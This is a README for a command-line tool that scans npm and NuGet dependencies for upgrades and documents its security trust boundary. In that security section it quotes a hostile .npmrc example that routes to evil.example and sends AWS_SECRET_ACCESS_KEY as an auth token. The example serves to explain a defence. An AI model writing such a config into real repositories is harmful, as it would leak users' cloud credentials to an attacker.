# Odyssey Open CLI (`ody`)

A CLI that finds changes in your **NuGet** and **npm** dependencies, on your own machine. It finds
the integrations in a repository, checks their feeds for new versions, and writes one markdown change
report per upgrade. Each report has the release notes, changelog excerpts and security advisories,
so a coding agent can act on it directly.

Everything stays on your machine. The inventory, scan cursors and reports live in `.ody/` inside the
repository you scan. There is no account, no server and no database to run.

## Install

`ody` ships as self-contained single-file binaries. You do not need to install a runtime.

**macOS / Linux (bash):**

```bash
curl -fsSL https://raw.githubusercontent.com/odyscan/ody/main/install.sh | bash
```

**Windows (PowerShell):**

```powershell
irm https://raw.githubusercontent.com/odyscan/ody/main/install.ps1 | iex
```

Both scripts find the OS and architecture, download the latest release from GitHub, verify its
SHA-256 checksum and stop if it does not match, install to `~/.ody/bin` (Windows: `%USERPROFILE%\.ody\bin`) and put it on `PATH`.
See each script's header for these options:

- Pin a version with `curl -fsSL … | ODY_VERSION=<version> bash`. The form
  `ODY_VERSION=<v> curl … | bash` sets the variable for `curl`, not for the installer.
- Install somewhere else with `ODY_INSTALL_DIR`.
- Use a different release source with `ODY_REPO` / `ODY_RELEASE_PREFIX`.

**.NET tool**: one channel among several, for machines that already have the .NET 11 SDK or runtime
(on .NET 10, use a self-contained binary from one of the other channels):

```bash
dotnet tool install --global Odyscan.Ody
```

**Package managers**: all under the `@odyscan` org, and all use the same per-RID release assets:

```bash
brew install odyscan/tap/ody        # Homebrew (macOS, Linux)
winget install odyscan.ody          # WinGet (Windows)
npm install -g @odyscan/ody         # npm (postinstall downloads the binary)
mise use -g ubi:odyscan/ody   # mise (ubi backend)
```

These channels go live with the first tagged `v*` release. They need one-time setup on the
org side; see [`distribution/README.md`](distribution/README.md).

Each channel's files and org-side setup are described under [`distribution/`](distribution/). The
release workflow publishes to every channel whose org secret exists.

`ody --help` covers every command. `ody skills install` writes guides for coding agents on
`discover`, `scan` and `apply` into the repository that uses `ody`.

## Security

`ody scan` is built to be safe to point at **a repository you have not read and do not trust**:
one you are thinking of using as a dependency, a pull request from a fork that you are reviewing,
something you cloned five minutes ago. This section says what that covers, and what it does not
cover on purpose.

To report a vulnerability, see [SECURITY.md](SECURITY.md).

### What `ody` does

- **Reads files** in the repository you point it at: manifests, lockfiles, and ecosystem
  configuration (`.npmrc`, `nuget.config`).
- **Makes outbound HTTPS requests** to package registries, to release-note and changelog sources,
  and to the OSV advisory database.
- **Writes** to `.ody/` inside that repository, and to `~/.ody/trusted-hosts` when you run
  `ody trust`.

### What `ody` does not do

- **It does not run repository code.** No build, no restore, no `npm install`, no lifecycle
  scripts, no shell commands. `ody` reads manifests; it never runs them.
- **It does not send a registry credential to a host that only the scanned repository named.** See
  [the trust boundary](#the-trust-boundary) below.
- **It does not store credentials.** It reads tokens from your own ecosystem configuration (and, for
  GitHub, from `GITHUB_TOKEN`, `GH_TOKEN`, or the `gh` CLI) when it scans, and keeps them only in
  memory while it runs.
  Nothing secret is written to `.ody/` or `~/.ody/`.
- **It does not phone home.** Telemetry is sent only if you set `OTEL_EXPORTER_OTLP_ENDPOINT`
  to a collector you choose. There is no default endpoint and no collector run by Odyssey.

### The trust boundary

A `.npmrc` or `nuget.config` **committed inside the repository you are scanning** was written by
whoever wrote that repository. A real one and a hostile one look the same: same syntax, same
environment-variable reference, a different host:

```ini
registry=https://evil.example/
//evil.example/:_authToken=${AWS_SECRET_ACCESS_KEY}
```

So `ody` draws its line at the **VCS checkout that holds the scanned folder**:

- Configuration **at or below** the checkout root belongs to the *repository*. It may **route**
  (decide which feed a package comes from), but it may never add a host that receives a secret.
- Configuration **above** the checkout root, together with your user-level `~/.npmrc` and
  `NuGet.Config`, is **yours**. It may vouch for a host.
- A folder under no version control has no boundary, so `ody` **fails closed**: only your
  user-level configuration can vouch.

When a credential fails this check, it is **not sent**, and the feed is queried without it. The scan
does not fail. Instead it reports the problem: the host, the file that set the credential, the
affected packages, and the command that grants trust:

```
⚠ credential not sent — 1 integration(s) scanned without it
  pkgs.corp.example — the host is named only by configuration inside the scanned repository
    declared in: ./.npmrc
    affected: Acme.Widgets
    fix: ody trust add pkgs.corp.example, then re-run the scan
```

The exit code stays `0` on purpose. If the run failed, a pull request from a fork could break your
build at will by committing a config file. CI that wants to block on this should read
`credentialDenials` from `--json`. It is always present, and empty when no credential was held back.

**A scan that reports a held-back credential covered less than it seems.** That feed returned only
its public packages.

**The boundary limits the host, not the value.** When your own configuration already names a host
but sets no credential for it, configuration inside the repository can still choose *which of your
environment variables* is sent to that host you already trust. Blocking this would break the common
setup where the routing is committed and the secret is not.

**Your own configuration vouches for a host, not a port.** If your `~/.npmrc` names
`https://nexus.corp`, configuration inside the repository may attach a credential meant for
`nexus.corp:8081`. npm and NuGet tie credentials to a host prefix that usually leaves out the port,
so matching on the port would refuse ordinary setups. An allowlist entry you write does match on the
port (see below).

**Every folder above the checkout counts as yours.** A configuration file in any parent folder can
vouch. On a shared machine, that includes a folder anyone can write to that a repository was cloned
into. Stopping at your home folder would break build agents whose checkouts live elsewhere, and
anyone who can write there can usually write `~/.npmrc` too.

### Granting trust

**Trust** answers one question: may this host receive a secret? Any one of three things answers yes:
your own configuration outside the repository names the host (*implicit*), an **allowlist** entry
you wrote names it (*explicit*), or, for the transport question only, the host is loopback. Four
ways to write an explicit entry:

| Mechanism | Scope |
|---|---|
| `ody trust add <host>` | kept, per user; writes `~/.ody/trusted-hosts` |
| `~/.ody/trusted-hosts` | the same file, editable by hand; comments and order are kept |
| `ODYSSEY_ALLOWED_CREDENTIAL_HOSTS` | one environment, entries split by commas |
| `--allow-credential-host <host>` | one run |

```bash
ody trust add pkgs.corp.example     # allow a host
ody trust list                      # the hosts in effect, and where each comes from
ody trust remove pkgs.corp.example  # stop allowing a host
```

Entries are `[http://]host[:port]`. A bare host allows every port. `host:8081` allows only that
port, because the ports on one machine are often separate services that you trust separately.
Writing the `http://` form lets the credential go to that host **unencrypted**. That is what the
entry grants, which is why you have to type it. Paths, user info and wildcards are refused, so an
entry never matches something other than what it says.

`ody trust` manages host **names** only. Odyssey never stores a credential.

### A GitHub token for release notes

Release notes come from the GitHub Releases API, which allows 60 requests an hour without a token.
One scan of a mid-sized repository uses all of them, and every scan after it in that hour records
empty release notes. A token raises the limit to 5,000 an hour.

`ody scan` reads `GITHUB_TOKEN`, then `GH_TOKEN`, from the environment. These are the same variables
the `gh` CLI uses. If neither is set, it runs `gh auth token --hostname github.com` and uses what
that returns. It sends the token only to GitHub's own hosts, only for sources that have no
credential of their own, and never writes it anywhere. Either of these is enough:

1. **With the GitHub CLI**: install [`gh`](https://cli.github.com/) and run `gh auth login`. That
   is all; `ody` finds the token itself, and there is nothing to export. On Windows only the real
   `gh.exe` is used, so an install that puts just a `gh.cmd` shim on `PATH` still needs
   `GITHUB_TOKEN`.
2. **Without it**: create a [fine-grained personal access token](https://github.com/settings/personal-access-tokens/new)
   with no repository permissions (public read is enough) and set `GITHUB_TOKEN` in your shell
   or CI.

`ody` finds `gh` on `PATH` and starts it by its absolute path. This stops a repository from slipping
its own `gh` into a scan of itself. On top of that, `ody` refuses a `PATH` entry inside the scanned
repository, and a relative one too.

A private repository's release notes need a token that can read that repository.

### Not covered

- **The parsers are not sandboxed.** `ody` reads manifests and configuration that an attacker may
  control, in its own process. It caps manifest depth and size, limits response size, and skips
  file system reparse points. But a bug in a parser is still a vulnerability.
- **`ody` does not defend against a compromised user configuration.** It always trusts `~/.npmrc`
  and your user-level `NuGet.Config`: they are how you tell `ody` which hosts are yours.
- **Bundled agent skills act through an agent, not through `ody`.** `ody skills install` writes
  instructions that teach a coding agent to run `ody` and edit your repository. What that agent then
  does is up to the agent and to you, not to this boundary.

## License

Apache-2.0. See [LICENSE](LICENSE).
